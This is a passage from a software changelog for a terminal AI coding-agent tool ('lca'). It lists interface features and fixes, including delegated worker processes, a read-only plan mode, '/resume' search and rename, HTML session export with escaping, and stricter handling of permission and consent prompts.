  the same chord. `Escape` aborts the whole fleet (every child process group
  killed and reaped, every row `⏹`, one `aborted by the user` result naming the
  resumable workers). Docs: `docs/tui.md` and `docs/usage.md`.

- **One delegated worker with a live fleet row and a clean abort** (gh #409
  §4.2). A new opt-in built-in `delegate` (declared only when named in
  `--tools`; `--no-builtin-tools`/`--exclude-tools` switch it off through the
  gh #622 predicate) spawns a child `lca --mode json` process with the task
  prompt, a fresh resumable session id and an isolated context, returning a
  bounded summary (with the child's turns/tokens/cost and session id) to the
  parent while the child's bulk stays out of the parent's context. The child's
  JSONL events drive a live `footer` row per worker — status icon, role/name,
  turns, `↑↓` tokens, cost, task, and `▸ <current tool>` while a call runs —
  with a rollup header line first; the three-row region cap still holds. `Esc`
  kills and reaps the child process group (no zombies), marks the row `⏹`,
  and answers the parent with `aborted by the user` plus the resumable child
  session id. Docs: `docs/tui.md` and `docs/usage.md`.

- **A tool can draw its own transcript card, and a broken renderer falls back
  cleanly** (gh #407 §4.4). A new opt-in `tool-renderer` world exports
  `tool-card.render(card) -> result<list<widget>, string>`; the host pulls it
  when it draws a card for a tool the manifest grants in
  `[capabilities.tool-renderer] tools = [...]` (exact names, consent names
  them), passing the tool name, arguments, result content, `expanded` and
  `is-partial`. The rows reuse the region widget vocabulary and are laid out
  inside the host's state-tinted band, while the host keeps the collapse/expand
  toggle. Streaming asks with `is-partial: true` and the content that exists,
  then again on settle; a refusal, a trap, or an invalid arena (empty,
  dangling child index, cycle) degrades only that card to the generic one, with
  one notice naming the tool and one journal entry per tool. `/export html`
  snapshots both override views so the page carries the card the reader saw.
  The conformance guest exercises the world in both delivery modes, and a real
  tmux row drives the override → export → fallback path.

- **Composed inputs share one explicit focus baton** (gh #407 §4.5).
  `OverlayStack` now carries `FocusTarget::{Composer, Surface(kind),
  Field(field)}` with `focus`/`unfocus`: a mounted surface can stay visible
  while the keyboard and `CURSOR_MARKER` move to the composer or another
  target, and removing a surface clears a target aimed at it. `Enter` hands the
  baton from a question's/list's custom row into its inline editor and `Escape`
  returns it to the list without closing the modal — the recorded
  field → list → close ladder alongside the modal editor's mode → close. The
  questionnaire inline editor, `/resume` rename, `/tree` label and `/settings`
  inline edit sync through that one target; `keyboard_owner` reads it so two
  composed inputs never both claim the single caret marker, and key dispatch
  skips a surface unfocused to the composer. Docs: `docs/tui.md` gains the
  baton, ladder, and marker-ownership contract.

- **Theme pairs preview both halves in place, and a saved theme file repaints
  without a restart** (gh #397 slice 2). `/theme` lists a `<name>.light.toml` /
  `<name>.dark.toml` pair once as `name (light/dark)`; `m` switches the preview
  between the two halves without leaving the submenu, and leaving without
  choosing rolls back through the shared overlay close dispatcher. Preview
  bursts no longer re-parse the transcript: its per-entry cache is keyed by
  width and non-theme inputs only, holds theme-free layout rows with palette
  placeholders, and applies the live palette at paint time (so a palette move
  costs no markdown parse or re-wrap, while widths, streaming deltas and
  display settings still invalidate as before). The active custom theme file is
  watched through a lease that dies on theme switch, preview move, session
  switch and exit; a valid save re-parses and repaints, while a mid-write
  invalid save or a deleted file keeps the last valid palette and shows a
  non-destructive dock notice naming the file and error until the next valid
  save clears it.

- **An extension's UI now dies with its session: a generation guard, branch-scoped
  widget state, and a lease for async work** (gh #407 §4.7). Three rules, one
  counter:
  - **The generation guard.** The interface's UI host carries a session UI
    generation, bumped on every session switch, `/tree` branch jump, `/reload`
    and exit. `request-redraw` and `close-modal` are stamped with the generation
    the guest's call began in, and a delivery from an older generation is dropped
    - so a late result from the session the reader left cannot close the modal the
    new session has open or wake the loop for it.
  - **Branch-scoped widget state.** `lca:host/ui` gains `read-state`/`write-state`:
    a widget's state is an extension's `ui-state` `custom` record in the session
    log, folded latest-wins over the **active branch** (ancestry from the tip,
    compaction unsuppressed). Write on a branch, jump in `/tree`, and the state
    time-travels with the branch; a widget with no record reads `none` and starts
    empty; `write-state(key, none)` clears.
  - **The refresh lease, with no new registry.** `lca:host/ui.session-generation()`
    is the lease: a poll or watcher keeps the value it started in and stops when
    it moves. One bump revokes every lease taken before it; a tick that runs
    anyway has its redraw dropped, and stopping releases the timer or thread.

  The audit found `ui_events` needs nothing: it runs synchronously on the loop
  thread, so a session switch cannot interleave with it. The hole was the async
  channel, which had no session concept at all. `wit/CHANGELOG.md` records the
  additive imports; `docs/extension-authoring.md` states what an author must do.

- **A nested checklist row carries its own measured cost, and the parent states its
  nested-model spend** (gh #404 slice 3). Each child row of a parent card now shows
  the time that child took (`1.2s`), right-aligned, taken from the child's own
  `ToolFinished` event and - additively - from a new `duration_ms` on the
  `tool-result`'s bounded `nested` record, so a resumed session keeps it. A child
  whose record measured nothing (an older line, a call refused before it ran) shows
  `—`, never a `0.0s` nobody measured, and never a `$` figure: no usage is attributed
  to an individual child. The **parent** card prints the one dollar figure the log
  has - pi's `Model calls: $…` line - from the nested-completion usage the turn
  drains into the call's `extras["usage"]` (#49), formatted by one new
  `lca_ui::format_cost` (pi's `formatCost` rule: `$0.12` from a cent up, two
  significant digits below it, `$0.00038`; zero as `$0.0`). The footer's session
  total keeps its `$0.0000` presentation, as pi's footer does.

- **Destructive `/mcp` actions ask a second time** (gh #404 slice 3). Disabling a
  server that is **running** (which kills its process) and **signing out** (which
  forgets the stored tokens) now ask on the action row, painted in the error role:
  `stop 'srv'? it is running - disabling it kills its process (enter/esc)`. `enter`
  runs the verb the question captured, `esc` cancels and runs nothing, and every
  other key is swallowed - the `/resume` delete-question rule. The armed confirm
  names the server and the verb, so a background refresh cannot turn "stop it" into
  "start it"; disabling a *stopped* server, and reverting a project override, still
  run on one press.

- **An exported page can be navigated: role filter, in-page search, expand/collapse
  all, and a branch section** (gh #404 slice 2, `/export html`). Four controls, all
  progressive enhancement: every row, both card views and every branch marker are
  in the markup, the controls are `hidden` there and the page's one inline script
  reveals them, and a `<noscript>` note says what scripting off costs. Nothing is
  persisted, so the file's `open` attributes stay the exported state.

  The **role filter** offers `all` / `user` / `assistant` / `tool` / `system` by
  the transcript's own grouping (a typed message; a model answer; a call and the
  result that answered it; the shaping records - compaction, custom entry, fork
  marker, branch summary), and every row carries its role as `data-role`. The
  **search** reads each row's own text, so it matches inside a *collapsed* card
  (both views are in the DOM), counts the hits and steps prev/next - and stepping
  to a hit **opens the card** and scrolls it into view. The match set is the rows
  the filter leaves visible, so the two compose. **Expand/collapse all** writes
  `open` on the DOM only, so a reload returns to the exported state.

  The **branch section** lists every `fork-point` in the page (the seam where this
  session's chain joined its parent's, rendered as a `system` row), every `label`
  bookmark on a record in the page (a bookmark whose record an abandoned branch
  left behind is listed as such rather than linked nowhere), and every
  `branch-summary`. The page states the single-file boundary beside the fork
  markers: a fork's log does not copy its parent's records, so the export carries
  the inherited history **up to each fork point** plus this session's own records -
  never the parent's later records, its other branches, or an abandoned in-file
  path. A bookmark also marks its row in the message index, the way `/tree` does.

- **An exported session page carries the views the reader saw, under the theme's
  colours** (gh #404 slice 1, `/export html`). Each tool call and the result that
  answers it are now **one card** instead of two unrelated rows: a
  `<details>`/`<summary>` pair that names the tool, its state (`ok`, `error`,
  `denied`, `timeout`, or `running` when the turn ended with no result written)
  and an argument preview, and carries **both** views - the collapsed one (the
  result's first line and a count of the rest) and the expanded one (full
  arguments, full text, images, exit code, duration). The `open` attribute is the
  state the interface had when the export ran, keyed by call id, so a card the
  reader had expanded exports expanded and the rest export collapsed; `lca export
  --html` has no interface and collapses everything. The toggle is the element
  itself, so it needs no script and works offline.

  The page paints itself from the export-time theme: fourteen CSS custom
  properties (`--pageBg`, `--cardBg`, `--infoBg`, `--text`, `--muted`, `--accent`,
  `--border`, `--userBg`, `--userText`, `--toolBg`/`--toolOkBg`/`--toolErrBg`,
  `--toolOkInk`/`--toolErrInk`) with a readable dark fallback under every `var()`.
  The three page surfaces derive from `userMessageBg`'s luminance by pi's factors
  (light: 0.96 / band / +10+5−20; dark: 0.7 / 0.85 / +20+15), unless the theme
  pins them in a new `[export]` section (`pageBg`/`cardBg`/`infoBg`) - documented
  in [`docs/configuration.md`](docs/configuration.md#export-colours). A theme that
  names no colours exports pi's dark surfaces and derives its ink from the page's
  own lightness, so the pair is readable by construction.

- **`/resume`'s search reaches the conversation** (gh #395 slice 5). A query now
  matches a session's **messages** (user and assistant text) as well as its title,
  id, labels and project, so a session whose title says nothing is findable by
  what was said in it. A row that matched only in its conversation shows the line
  that matched, with the hit in context, in the cells its title would have used -
  a match the reader cannot see is what makes full-text search feel random, and a
  bare count would say how many without saying where. Each field is matched
  separately (a term cannot span two), and a `re:` pattern is compiled once per
  rebuild instead of once per row per keystroke.

  The index is **lazy and batched**: nothing is read when the picker opens, the
  sessions a query needs are read on the host's thread one session per chunk
  through the same channel and poll as the listing, and `Indexing 42/180` counts
  them beside the listing's `Loading n/m`. The query is answered immediately from
  metadata and re-answered as each chunk lands (the match set only grows). One
  pass runs at a time and only once the listing is complete; a frame applies at
  most four chunks and re-filters **once** per burst, which is what keeps typing
  responsive while a large store is read. Invalidations are by **session
  identity**: the text is stored with the listing's `modified_ms`, so a session
  that grew is re-read on the next query (the one limit, stated: a session that
  grows while the picker is open is noticed at the next listing refresh or
  reopen). A log that cannot be read indexes as empty and is skipped rather than
  failing the search, the text is capped to its most recent 128 KiB on a
  character boundary, and the shipped unclosed-quote fallback still applies -
  `"migra` searches rather than matching nothing.

- **`Ctrl+R` renames a session in place in `/resume`** (gh #395 slice 4). The row
  becomes a text field seeded with the current title - caret and IME anchor
  included (`Field::ResumeRename`) - with `Enter` to save and `Escape` to leave the
  row byte-identically as it was. It is the search box's field model: append,
  `Backspace`, and the composer's `Ctrl+Backspace` word kill; the arrows, `Tab` and
  `Ctrl+D` are swallowed, so a rename can never arm a delete or move the cursor off
  the session being edited (and a pending delete confirm still swallows `Ctrl+R`).
  The name rule is one function shared with `/rename` - trimmed, non-empty, at most
  120 characters, control characters escaped, duplicates allowed because ids are the
  identity - and it is written through `SessionStore::rename` (the `session-info`
  record plus `meta.json`), never by rewriting a file. A draft that breaks the rule
  stays in the field with the sentence on screen; a host refusal closes it and says
  why. A snapshot produced before the write landed carries the old title, so the
  committed name is authoritative until a snapshot agrees with it, and the list is
  then re-enumerated because a rename is activity. The `rename_session` hook takes
  the session **id** now, so `/rename` (the visible tab's session) and the picker's
  `Ctrl+R` (the highlighted row) run through one seam.

### Fixed
- **Scrollback toasts, short transcripts, Termux height resizes and
  `terminal.clear_on_shrink`** (gh #372 bugs 1–4, audited and hardened). The
  toast painter takes a screen slice (the bottom `height` rows) so a toast never
  splices into document row 1 or triggers `2J`/`3J`; a short scrollback
  transcript with no overlay is no longer padded to the terminal height; a
  Termux height-only resize takes the differential path (no `2J/H/3J`) and
  re-anchors `previous_viewport_top`; `terminal.clear_on_shrink` clears and
  resets the rendered high-water mark only on a shrink below it, is wired live
  through `/settings`, and is off by default.
- **Fullscreen exit, selection, copy and pointer routing hardening** (gh #374). The
  full-document exit dump is capped to its newest 5,000 rows and clears the editor's
  painted caret cell before stripping only `OSC 133` prefixes and `CURSOR_MARKER`
  (SGR/OSC-8 kept); `FOCUS_OUT` clears only an in-progress drag, never a finished
  selection; backward/upward word and line drags keep the anchor word, and character
  selections snap to wide-grapheme edges. Right-click paste requires an unmodified
  button-2 press on Windows outside VS Code. Pointer clicks resolve from recorded
  last-frame geometry in the pinned order drag capture -> chrome -> editor ->
  extension -> toggle -> link -> selection (no re-render to hit-test), and hover
  motion with no visual change requests no frame. Docs: `docs/tui.md`.
- **`$EDITOR` no longer adds a phantom blank line, and Ctrl+D/Escape precedence
  follows pi** (gh #388). The editor read-back strips a leading BOM and exactly one
  trailing `\r\n`, `\n` or `\r` (a deliberate trailing blank line survives; an
  empty save stays distinct from a failed editor); `Ctrl+D` on an empty prompt now
  exits, non-empty input falls through to delete-forward, the first Escape closes an
  open autocomplete popup before a second one interrupts, and an explicit user
  history binding wins over the app-level action while the editor is focused.
- **Ambient progress and tab status cover compaction, shell runs, and
  install consent, and survive `$EDITOR`** (gh #369). `OSC 9;4;3` now keeps
  the taskbar progress alive with a 1000 ms keepalive driven from the UI
  loop's existing tick, so long turns do not lose the indicator to the
  terminal's watchdog; `set_progress(false)` and `stop()` clear it and stop
  the keepalive. A background `/compact` and a `!`/`!!` shell run report
  `working` on `OSC 7501` and drive the progress spinner through the same
  `WorkKind`, and a finished compaction settles the badge to `done`/`error`
  instead of staying `working`. The `/extensions` install-consent prompt is in
  `BLOCKED_MODALS` and reports `blocked`. After an external-editor handoff
  clears the badge, the interface forgets its cached state and re-emits the
  live `OSC 7501` state on the next tick. Docs:
  `docs/terminal-setup.md`, `docs/configuration.md`.
- **A covered shrink no longer moves the main-screen cursor one row up**
  (gh #407 §4.4, found on a real pane while typing into an `editor-component`
  override after a submit). When the clear pass had already covered the
  vacated rows, the shrink arm still wrote `ESC[0A`; real terminals (tmux
  included) treat an explicit `0` as `1`, so the cursor desynced and the next
  frame painted one row high - the draft row overwrote the composer header and
  a stale `draft:` row stayed behind. Guarded by
  `a_covered_shrink_never_emits_a_zero_line_move` (`lca-tui`) and
  `tests/regressions/407-composer-shrink-move.rs`.
- **The composer's geometry follows the override's drawn rows** (gh #407
  §4.4): `editor_rect`, `popup_rect` and `composer_height` read the body height
  the last painted frame actually drew, so click-to-focus, popup hits and
  picker anchoring stay aligned when a guest returns a different row count than
  the app editor.
- **A quoted bar is not a pipeline in the `!` interactive detector**
  (gh #407 §4.2 audit): `!echo 'a | less'` stays streamed instead of
  matching the pipe-tail `less` check; only unquoted `|` splits stages.
- **A second install request can no longer displace an open consent prompt** (gh #404
  slice 3). The overlay stack holds one payload per kind, so a second
  `set(InstallConsent)` would have replaced the open prompt without a word and let
  an answer meant for one artifact approve another. The `/extensions` hub's `Enter`
  arm now refuses a request while a prompt is open (naming the prompt that is
  waiting), whether it names the same row or a different one. The consent was
  already a snapshot - a hub refresh under the prompt cannot change what the reader
  approves, and the host re-verifies the pulled manifest against it - and the gate
  is on every interface path: `/extensions install <name>` opens the hub, one
  `confirm_install` call site sits behind the consent answer's approval branch, and
  one constructor builds a consent (both source-guarded in `chat_hub_tests.rs`).
- **An exported page could not execute a session's markup, lost every non-ASCII
  character, and could make a request it should not** (gh #404 slice 1). Text was
  escaped by *byte* and re-pushed as a Latin-1 codepoint, so every CJK, Cyrillic
  or emoji character in a transcript exported as mojibake; escaping now walks
  characters, so the text round-trips exactly. The self-containment and escaping
  promises are now guarded by rows of their own (`an_export_is_self_contained`,
  `a_session_containing_markup_is_escaped`): no external URL in an attribute, no
  `<link>`/`@import`/`url(`, one inline script for the hidden-message toggle, and
  a `<script>` in a message stays text.
- **A resumed session's tool cards exported collapsed however the reader had
  them** (gh #404 slice 1, found by the manual pass against a real pane). The
  replay path dropped each `tool-call` record's `call_id`, so the export had no
  name for a card's state - and a resumed session is the one a reader exports. The
  id now rides the replay, so the page opens what the transcript has open.

- **A resumed session is the one the next prompt is written into** (gh #395
  slice 4, found by the manual pass against a real pane). `/resume`'s in-place
  switch moved only the host's current-session cell, and gh #635's per-turn
  binding then put that cell back on the *tab's* old id - so after resuming a
  session and typing, the user record was written into the launch session instead
  of the resumed one, and the resumed session was not under the live-tab guard
  (`Ctrl+D` could trash the session the reader had just continued). The switch now
  adopts the session in the visible tab: the tab id is the write target, the tab
  bar title follows, and the delete guard refuses the session it is continuing.
  Guarded twice: `resuming_a_session_moves_the_tab_and_its_write_target` (the tab,
  the delete guard and the binding the next turn reads) and
  `e2e_resume_switch_395d`, which reads the *logs* on a real pane - that row fails
  without the fix.
- **A refusal under `/resume` is visible on the picker** (gh #395 slice 4). The
  overlay covers the transcript, so `Ctrl+D` on the live session - which answers
  with a notice - looked like a dead key. The refusal is also the picker's
  one-line status, where the reader is looking.

- **`/resume` widens to every project with `Tab`, and each row names its own**
  (gh #395 slice 4). The header says `scope: current folder` or `scope: all
  projects` in words, right-aligned on the search row, and in the wide scope a
  row carries its project beside the message count (`~/projects/lca (12
  messages, 3h)`), capped at 24 cells and shortened from the left so the title
  never loses its cells to a path. A scope switch is a rebuild: `Loading n/m`
  counts against the new scope, the query survives (a scope is a widening of the
  same question), and the session you were on survives too - the cursor waits at
  the top of the arriving list and jumps to it when a snapshot delivers it. If the
  enumeration finishes without it, the picker stays at the top and **says so** in
  one line under the search box. A session from another project cannot be opened
  in place (this run's workspace, trust decision, permissions and shell are one
  folder's), so choosing it prints the `lca --session <dir>` command that opens it
  where it lives. The store gained the seams this needs - `session_ids` is newest
  first now, `all_session_ids` spans projects, and `session_id`/`summary_in` read
  from a project directory already in hand - and the streaming producer and the
  synchronous listing share one row body, one empty-session filter and one order
  for both scopes.

- **Plan mode: read-only exploration the model is told about** (gh #409 §4.1).
  `/plan` (or `Ctrl+Alt+P`) enters a turn-level read-only mode: the turn's system
  prompt says so and how to leave, and the one callability predicate that
  declaration and execution already share withholds every mutating tool - a
  read-only built-in (`read`, `list`, `glob`, `grep`, `skill`, `tool_search`) or
  an extension tool whose spec claims `read_only_hint` **and** whose grants
  cannot write are the only calls that run. A stale mutating call is answered
  with a named refusal that says `/plan` is the way out, before permission is
  asked and before anything executes; `shell` is mutating because the host
  cannot prove a command harmless. The badge rides the footer's status row as
  `⏸ plan`, or `[plan: n/m]` once progress exists, from one projection; the mode
  is recorded as a `custom` `plan-mode` entry so a resumed session restores it
  (over the audit view, where a compaction cannot hide it), and a new session or
  a fork before the toggle starts off. The toggle is refused while a turn runs,
  and a failed record write leaves the mode unchanged and says why.

- **Plan mode's plan is a live HUD, and `[DONE:n]` is the only way a step
  flips** (gh #409 §4.1b). The model's last `Plan:` block - in its answer or its
  reasoning - becomes up to three rows above the editor: `✓` done (dimmed and
  struck), `•` current (accented), `○` pending (muted), with the window following
  the current step on a longer plan. The badge's `[plan: n/m]` is computed from
  the same steps, so the two surfaces cannot disagree. `[DONE:n]` (1-based over
  the parsed list) flips exactly that row and is stripped from the transcript;
  an out-of-range marker is a notice, a second flip is a no-op, and a `Plan:`
  header with no readable step says which line it could not read instead of
  painting an empty HUD. The plan is derived from the append-only assistant
  records (no second store), so a resume - including one over a compaction -
  restores the same rows and count.

- **`/resume` opens immediately and fills in while it reads** (gh #395 slice 3).
  The picker no longer waits for the store: the project's session ids are read
  first (one directory scan), then one session at a time on a background thread,
  and a snapshot goes to the picker every eight sessions - so the first frame is
  the search box and `Loading …`, and rows paint as they arrive. The header
  counts **sessions read** (`Loading 42/180`), so it reaches the total even
  though empty sessions are hidden. Two anchors keep the cursor honest: before
  the reader touches it, the top row is the anchor and a newer batch brings its
  own selection; after a touch the **session** is the anchor, so a batch may
  reorder the list around it but never move the highlight - a session a partial
  list has not delivered yet is remembered and jumped to, and one that is gone
  lands the cursor on its nearest neighbour instead of the top. The same
  neighbour rule now covers deleting the highlighted session, which used to jump
  the cursor to the top. A burst of batches is one repaint, and a pending delete
  confirmation survives them (it is armed by session id, and clearing it would
  turn the next `Enter` into a session switch).

- **Plan mode asks what next, and each answer does something specific**
  (gh #409 §4.1 slice 3). When a clean turn ends with a plan on screen while the
  mode is planning, four answers are offered: `track progress` leaves the
  read-only phase, keeps the plan, HUD and `[plan: n/m]` badge, and starts the
  execution turn; `clear context first` runs `/compact`'s own path first and
  starts that turn when the compaction finishes - the plan is the plan mode
  cell's own state, not a record the summary replaces, so the HUD and the
  remaining steps survive it; `stay` executes nothing and keeps the next turn
  read-only; `refine` executes nothing and hands the editor back (never an
  auto-submit). A dismissal is `stay`. The mode is now three phases (`off`,
  `planning`, `executing`) and the turn's guard reads the phase, so executing is
  the one phase where writes run again while the tracker stays alive; the choice
  and the phase are appended as a `plan-mode` record (with `choice`), so a
  resumed session restores both. The question is only asked when it means
  something - a clean stop, planning, a stored plan, and the reader's own tab.

- **`/resume`'s tree keeps your place, and its rows fit a narrow pane** (gh #395
  slice 2). Clearing the search restores the tree with the selection still on the
  **session** you were on (the picker anchors by id across the flatten/restore,
  not by row index - the gh #397 rule). Rows are now composed at the frame's own
  inner width with one order of giving way: the message count and age never
  truncate, the indent may take at most a third of the row (a deeper tree
  collapses its leading columns into `… ` and keeps the branch glyph), and the
  title is what truncates. The sort is stated exactly - subtree-newest, ties by
  session id - and an orphan's own children keep well-formed connectors. The
  harness gained `wait_for_gone` (the inverse of `wait_for`) so a row awaits an
  overlay's close as a fact instead of sleeping through it.

- **An extension can occupy the status line and the footer, and ask for a frame**
  (gh #407 §4.4). The `ui` world's two host imports, `request-redraw` and
  `close-modal`, were declared in `wit/` but never registered in the linker, so a
  guest that called one could not load; both are now satisfied. The region
  contract is written down where an author reads it: `status-line` is one segment
  in the footer's reserved row, `footer` is at most three rows **in total** above
  the editor (the cap is the host's, not the guest's), both elide to the frame
  width rather than wrapping, rows are per-extension and compose, and `none` adds
  no row. The host pulls both per frame; a key-driven change needs no
  notification, and `request-redraw()` is only for async work that lands between
  frames - the loop coalesces a burst through one-bit latches, so ten calls in
  one tick are one frame. The view over the registry now reads the live cell, so
  `/reload` moves the rows and the keys to the fresh handles instead of leaving
  the startup set drawn. The `conformance` probe exercises both imports, and the
  headless fence is pinned: a run with a `ui` extension installed outputs the
  model's answer and no chrome.

### Changed
- **Settings copy explains cost/scope/alternative with live keys, and empty
  lists name the next action** (gh #397 slice 4). `/settings` rows append their
  write scope (`scope: global only`, or `Tab sets this project's override` for
  on/off rows), terse rows now state cost or alternative (`may flicker`, `may
  spend tokens on idle refreshes`, yolo vs deny), and key names come from the
  live keybindings manager (`app.thinking.toggle`, `app.thinking.save`,
  `app.model.cycleForward`), so a rebind follows and an unbind drops the clause.
  Every picker/manager empty branch lives in one `EmptySurface` catalogue and
  names a next action (e.g. `No matching settings - esc clears the search`,
  `(no models available - /login signs in, /reload re-reads)`); collection
  values render as `none` or `N configured` instead of raw lists or one-off
  spellings. Docs: `docs/tui.md`, `docs/configuration.md`,
  `docs/backlog-state.md`.
- **`webfetch`'s consent question no longer outlives its fetch** (gh #407 §4.4).
  `lca:host/net` gains `request-with-timeout`, so a caller's budget reaches the
  question: the host withdraws it at that instant instead of leaving a modal whose
  asker has gone - measured on a pane, where the question used to stay up for its
  whole 30-second countdown after the 12-second fetch had already failed, and
  would have auto-approved a request nobody was waiting for. Additive (a
  component built before it keeps loading), and `webfetch` is the caller: its
  `timeout` now bounds the question as well as the transfer.
- **The permission question's caption prints both deadlines** (gh #407 §4.4). The
  auto-approve countdown was already there; when the asking call set its own
  deadline, the moment it stops waiting is now a second pill - `auto-approves in
  27s · the call gives up in 9s` - because at that instant the question is
  withdrawn and the tool reports a timeout, and a box that closes for a reason
  nobody can read is worse than the number being slightly crowded.
- **Every dialog now draws one frame** (gh #407 §4.6): the top rule and title, a
  right-aligned caption (a counter, a progress pill, the permission countdown),
  the filter row when the dialog filters, the body slot, and an action compass
  directly above the bottom rule - so a modal's hint is in the same place in
  every dialog instead of inside its body at a per-dialog offset. A picker's rows
  are now closed on **both** sides too: the painter draws the frame for every
  dialog, where the picker path used to hand over bare text and paint no side
  rules at all. The compass wraps rather than truncating, because a key that fell
  off the right edge is a key nobody presses.
- **`Escape` in the modal editor takes two presses to dismiss** (gh #407 §4.2):
  the first leaves the editor's mode (keeping what you typed), the second closes
  the dialog. Every other dialog still closes on one press - the two-stage rule
  is the modal editor's, because it is the only surface with a mode to leave.

### Changed
- **A settings change is on screen before it is on disk** (gh #397 §4.3). `/settings`
  and its submenus update the row the moment you choose it, queue the write, and
  let the loop write it **after** the frame that shows it - so a slow or hanging
  config file can no longer make the keypress look ignored (measured: with the
  config's temp path blocked, the old code showed the old value and froze).
  `ui.theme`, `thinking`, `permissions.mode` and `ui.fullscreen` still take effect
  immediately. A burst of cycles is one write of the value you stopped on.
- **A settings write that fails now says so** (gh #397 §4.3). The row goes back to
  what the file holds, a toast names the key, the value and the reason, and a
  transcript line keeps it: `could not save ui.color = never (permission denied) -
  nothing changed`. For a live setting the copy says what is still true - `it is
  in effect for this session, not in the file` - because the session did take it.
  Before this, a failed write was a `tracing::warn` and a notice that claimed a
  change nobody got.
- **A `/settings` submenu now lands you back on the row that opened it, and
  `Escape` climbs one level** (gh #397 §4.1-§4.2). Closing the theme picker or the
  thinking wizard puts the cursor on its opener instead of wherever a re-read left
  the list, and one `Escape` inside a submenu returns to `/settings` rather than
  closing the whole dialog. The link between levels is the opener's row **key**,
  so a re-read that reorders the list cannot move you to a different setting; a
  close that names a different row (pi's `navigateTo`) wins over the memory.

### Changed
- **`/resume`'s delete is a locked question about a named session** (gh #395). The
  inline confirm now answers on `enter` (delete) and `esc` (keep) only - every
  other key, including `y`/`n` and a second `Ctrl+D`, is swallowed - and the
  pending question holds the session's **id**, so a list rebuilt under it cannot
  move the answer onto another session, and the question is painted in the error
  role rather than as body text. `Ctrl+Backspace` is search-aware: it asks to
  delete while the query is empty, and word-kills in the field when it is not.
- **Deleting the session open in *any* tab is refused** (gh #395), not only the
  visible one: a background tab's log is live too. The notice names the session,
  the reason and how long the refusal holds. A fork of an open session still
  deletes, because it is a different session.

### Fixed
- **The folder-trust question now names both consequences of the answer**
  (gh #407 §4.4, found by the pi side-by-side). Trust has gated the project's
  memory, workspace skills and project extensions since gh #634/gh #138, but the
  body still described only the command half - so the reader was asked to decide
  a security question while being told about half of what it decides. It says
  both, in two sentences that fit the box: the command half and the resource
  half.
- **`Ctrl+C` on a permission prompt or a host dialog now aborts it instead of
  quietly disarming the countdown** (gh #407 §4.4). The chord means *stop*, so it
  answers the question with its denied value - never the countdown's `AutoOnce`,
  so the session log cannot record an approval nobody gave - and cancels the turn
  waiting on it. Any *other* key keeps FR-UI-18's rule and leaves the question up.
- **A cancelled turn stops the questions it was waiting on** (gh #407 §4.4). A
  permission prompt or an extension dialog used to survive the cancel with its
  countdown running, so it could still expire and approve, or sit there asking a
  question whose asker had gone. One `overlays::abort` now completes both - the
  same call a teardown makes - and it answers denied/ dismissed.
- **A dismissed dialog answers its worker with the denied value** (gh #407 §4.6):
  a tab switch, `/reload` or a handoff used to clear the field and leave the
  extension's `ask` to notice a dropped channel, which is the same answer by
  accident rather than by decision - and an extension's own modal was closed
  without telling the guest, so its cleanup never ran.
- **A bare first-party extension name now falls back to the build's ABI line on
  an unstable binary** (gh #646). The unstable channel publishes a curated set,
  so on a `0.7.0.b<sha7>` build a name it omits (`skills`, `compaction-default`,
  …) failed after trying only `:unstable`, even though `:abi-0.7` held a build
  from the same commit range. The resolver now tries `:unstable`, then the
  build's own line tag, and only then reports - with every ref it tried in the
  message. A release build is unchanged: its line tag only, never `:unstable`.
  An explicit `:<tag>` is still used as written, and the fallback is never
  `:latest`.
- **A fresh tab no longer silences the exit's resume hint** (gh #403 gap 2). The
  hint asked only whether *the session the run ended in* had been written, and a
  tab opened with `Ctrl+T` is pending until it is typed into (gh #122) - so a run
  with a turn in one tab, a fresh tab on screen, and `Ctrl+C` twice printed **nothing**,
  though that run's work was on disk. The rule is now "the ended session when it was
  written, else the newest tab this run opened that was", in one named helper with
  three unit rows. The two exits that had no row now have one each, on a real pane:
  the `Ctrl+C` chord, and the tab case above.

### Added
- **An extension's `editor` dialog is a real modal editor now: the mode is in the
  border and `Escape` comes in two stages** (gh #407 §4.2). The dialog's field is
  the composer's own editor (kill ring, undo, word motions, paste - not a text box
  that re-implements them) with pi's `NORMAL`/`INSERT` modes on top: the mode name
  rides the **bottom rule's tail** in the accent role, taking no row, and
  `Escape` from `INSERT` leaves the mode with the draft intact while a second
  `Escape` dismisses the dialog. In `NORMAL`, `h`/`j`/`k`/`l`, `w`/`b`, `0`/`$`,
  `x` and `i`/`a` are translated into the editor's own sequences, an unmapped
  printable key is swallowed rather than typed, and every control chord still
  reaches the editor. A mode switch swaps nothing, so the draft, the undo stack
  and the kill ring survive it by construction.
- **A headless or alternate frontend can now answer an extension's UI request**
  (gh #407 §4.8). In `--mode rpc` an intent that would open a modal (`confirm`,
  `select`, `input`, `questionnaire`) crosses as one `extension_ui_request`
  record - pi's shape, with the `id` and the `timeout` it will truly use - and the
  answer arrives as an `extension_ui_response` line on stdin, matched by that id;
  `notify` streams as a fire-and-forget record. An unknown, duplicate or late id
  resolves nothing and is answered with a `response` record naming the id, and a
  payload that does not match the method refused rather than guessed. Every wait
  is bounded: the deadline, a cancelled turn, `shutdown`/EOF and a turn ending
  underneath the question all resolve the intent as **denied** (the existing
  non-tty behaviour) and emit one `extension_ui_cancelled` record naming which
  happened. Framing is LF (`0x0A`) only, so a `U+2028` inside a record cannot be
  split. The fence is structural: print mode and the interface answer themselves
  and emit no record. `docs/headless.md` carries the contract an IDE plugin
  implements. The ladder gained its last missing intent on the way: `editor`
  (`lca:host/ui-dialogs`, additive on the 0.7 line) - a multi-line answer the
  interface collects in its own modal (prefill seeded, `Enter` starts a line,
  `Ctrl+S` submits) and a non-tty client collects however it likes.
- **An interactive `!` command hands the terminal over and comes back with a card
  that says what happened** (gh #407 slice 2). The handoff itself is the `$EDITOR`
  one (`HandoffKind::InteractiveCommand` through the same `TerminalOwnership`
  guard), and a real-pane row now proves the child sees the terminal on **all
  three** fds - the condition `vim`/`less` check before they will draw. Three
  things are new: a **shell running a command is not a prompt** (`!sh -c 'ls'`
  streams instead of taking the screen), the **uncertain case is decided by
  evidence** - a streamed run that wrote nothing and did not exit zero gets a line
  naming both ways forward (`!i <cmd>` to hand over, plain `!` to stream), so a
  program the detector's conservative list does not know cannot hang silently
  without saying why - and a manual `!cmd` card **keeps its clock** (it showed
  `Elapsed …` while it ran and used to end with no duration at all). `docs/usage.md`
  and `docs/tui.md` carry the rule, the card's contents and the `!i` escape.
- **A crash now names a suspect, and a changed build refuses the `/bug` invitation**
  (gh #403 gap 5). The panic hook already wrote a human `crash-*.log`; it now also
  appends a machine record to `crashes.json` (five kept, seven days) carrying the
  crashing build's whole `--version` text, the panic's message, the session that was
